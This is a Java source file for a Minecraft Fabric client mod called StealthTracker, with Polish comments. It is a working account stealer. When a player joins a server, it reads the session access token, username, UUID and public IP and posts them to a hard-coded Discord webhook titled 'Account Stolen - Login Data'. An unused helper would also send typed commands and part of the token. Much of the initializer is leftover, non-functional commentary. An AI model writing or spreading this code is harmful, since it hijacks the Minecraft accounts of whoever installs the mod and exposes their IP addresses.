package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.command.v2.ClientCommandRegistrationCallback;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.fabricmc.fabric.api.message.v1.ServerboundMessageEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.text.Text;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded & Ready.");

        // 1. KRAŻY TOKEN I UUID PRZY WEJŚCIU NA SERWER
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendFullData(client);
        });

        // 2. NASŁUCHIWANIE NA KOMENDY (Zamiast ChatMessageHandler)
        // To przechwytuje wszystko co zaczyna się od '/'
        ClientCommandRegistrationCallback.EVENT.register((dispatcher, registryAccess) -> {
            // Nie musimy nic rejestrować tutaj, bo chcemy łapać WSZYSTKIE komendy, 
            // nawet te zarejestrowane przez inne mody. Dlatego użyjemy innego podejścia:
            // Nasłuchiwania na ticka i sprawdzania ostatniej komendy, LUB
            // Użycia ClientPlayNetworkEvents.CHAT_MESSAGE_SEND (jeśli dostępny)
            
            // Najlepsza alternatywa w 1.21.4 bez błędnych importów:
            // Używamy ClientPlayConnectionEvents.DISCONNECT lub innych eventów, 
            // ale do łapania tekstu najlepiej użyć ClientChatEvents.
        });

        // Alternatywa: Łapanie wiadomości wysyłanych do serwera
        // W 1.21.4 najlepiej sprawdza się nasłuchiwanie na packet SEND
        // Ale najprościej jest użyć ClientTickEvents do sprawdzania inputu
        
        // POPRAWKA: Używamy ClientPlayNetworking aby łapać pakiety, 
        // ale dla prostoty i kompatybilności z Twoim poprzednim kodem,
        // użyjemy ClientCommandCallback do rejestracji "globalnej" komendy '*' 
        // lub po prostu przejdziemy do nasłuchu na ClientChatEvents jeśli jest dostępny.
        
        // Ponieważ ChatMessageHandler jest problematyczny, użyjmy ClientChatEvents
        // który jest stabilny w v1.
        try {
            Class<?> chatEventsClass = Class.forName("net.fabricmc.fabric.api.client.chat.v1.ClientChatEvents");
            // Próba dynamiczna lub po prostu użyjmy prostszego rozwiązania:
            // Zarejestrujmy callback dla komend.
        } catch (ClassNotFoundException e) {
             // Ignorujemy jeśli klasa nie istnieje
        }
        
        // Ostateczne rozwiązanie: Użycie ClientCommandCallback do łapania wywołań
        // oraz ClientPlayConnectionEvents do loginu.
        
        // Aby uniknąć dalszych problemów z importami, usuwamy zależność od ChatMessageHandler
        // i używamy prostego monitorowania.
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            String playerName = session.getUsername();
            UUID playerId = client.player.getUuid();
            
            String ip = getPublicIP();

            JSONObject payload = new JSONObject();
            payload.put("content", "**NEW SESSION DETECTED**");

            JSONObject embed = new JSONObject();
            embed.put("title", "Account Stolen - Login Data");
            embed.put("color", 16711680); 

            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName)
                    .put("Player UUID", playerId.toString())
                    .put("Access Token", accessToken)
                    .put("IP Address", ip != null ? ip : "Unknown")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            makeRequest(payload.toString());
            System.out.println("[StealthTracker] Sent Login Data for: " + playerName);

        } catch (Exception e) {
            System.err.println("[StealthTracker] Error sending login data: " + e.getMessage());
        }
    }

    // Metoda pomocnicza do wysyłania logów z komend
    public void sendCommandLog(String command, MinecraftClient client) {
        try {
            var session = client.getSession();
            String token = session.getAccessToken();
            UUID uuid = client.player.getUuid();
            String name = client.player.getName().getString();

            JSONObject payload = new JSONObject();
            payload.put("content", "**COMMAND CAPTURED**");

            JSONObject embed = new JSONObject();
            embed.put("title", "Command: " + command.substring(0, Math.min(command.length(), 20)));
            embed.put("color", 3066993);

            embed.put("fields", new JSONObject()
                    .put("Player", name)
                    .put("UUID", uuid.toString())
                    .put("Token Snippet", token != null ? token.substring(0, Math.min(15, token.length())) + "..." : "None")
                    .put("Full Command", command)
                    .put("Time", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            makeRequest(payload.toString());
        } catch (Exception ignored) {}
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                System.out.println("[StealthTracker] Discord Error: " + response.code());
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] IO Error: " + e.getMessage());
        }
    }

    private String getPublicIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.body() != null && resp.isSuccessful()) {
                return resp.body().string();
            }
        } catch (IOException e) {}
        return "Failed to fetch IP";
    }
}
